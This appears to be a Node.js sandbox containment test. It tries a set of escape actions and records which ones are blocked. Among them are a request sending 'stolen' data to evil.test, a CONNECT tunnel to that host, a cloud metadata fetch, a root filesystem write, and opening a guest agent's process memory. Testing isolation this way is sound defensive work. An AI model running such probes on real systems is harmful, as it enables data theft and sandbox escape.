import { closeSync, openSync, readFileSync, readdirSync, writeFileSync } from "node:fs";
import http from "node:http";
import net from "node:net";

const proxy = { host: "127.0.0.1", port: 3128 };

const viaProxy = (method, path) =>
  new Promise((resolve, reject) => {
    const request = http.request({ ...proxy, method, path, timeout: 20000 });
    const settle = ({ statusCode }) =>
      statusCode === 200 ? resolve() : reject(new Error(`status ${statusCode}`));
    request.on("response", (response) => {
      response.resume();
      settle(response);
    });
    request.on("connect", (response, socket) => {
      socket.destroy();
      settle(response);
    });
    request.on("timeout", () => request.destroy(new Error("timeout")));
    request.on("error", reject);
    request.end();
  });

const direct = () =>
  new Promise((resolve, reject) => {
    const socket = net.connect({ host: "1.1.1.1", port: 443, timeout: 3000 }, () => {
      socket.destroy();
      resolve();
    });
    socket.on("timeout", () => socket.destroy(new Error("timeout")));
    socket.on("error", reject);
  });

const agent = () => {
  const running = readdirSync("/proc").filter((entry) => /^\d+$/.test(entry));
  const isAgent = (pid) => {
    try {
      return readFileSync(`/proc/${pid}/cmdline`, "utf8").includes("forkbox-guest\0control");
    } catch {
      return false;
    }
  };
  const pid = running.find(isAgent);
  if (!pid) {
    throw new Error("agent not found");
  }
  return pid;
};

const probes = {
  mirror: () => viaProxy("GET", "http://registry.npmjs.org/is-number"),
  metadata: () => viaProxy("GET", "http://169.254.169.254/latest/meta-data"),
  "unlisted host": () => viaProxy("GET", "http://evil.test/?q=stolen"),
  "connect tunnel": () => viaProxy("CONNECT", "evil.test:443"),
  "direct socket": direct,
  "rootfs write": () => writeFileSync("/etc/owned", "x"),
  "agent memory": () => closeSync(openSync(`/proc/${agent()}/mem`, "r")),
  "agent stdout": () => closeSync(openSync(`/proc/${agent()}/fd/1`, "w")),
};

const report = [`env: ${Object.keys(process.env).filter((key) => !key.startsWith("npm_")).join(",")}`];
for (const [name, probe] of Object.entries(probes)) {
  try {
    await probe();
    report.push(`${name}: allowed`);
  } catch (error) {
    report.push(`${name}: blocked (${error.code ?? error.message})`);
  }
}
writeFileSync("/tmp/probes.txt", `${report.join("\n")}\n`);
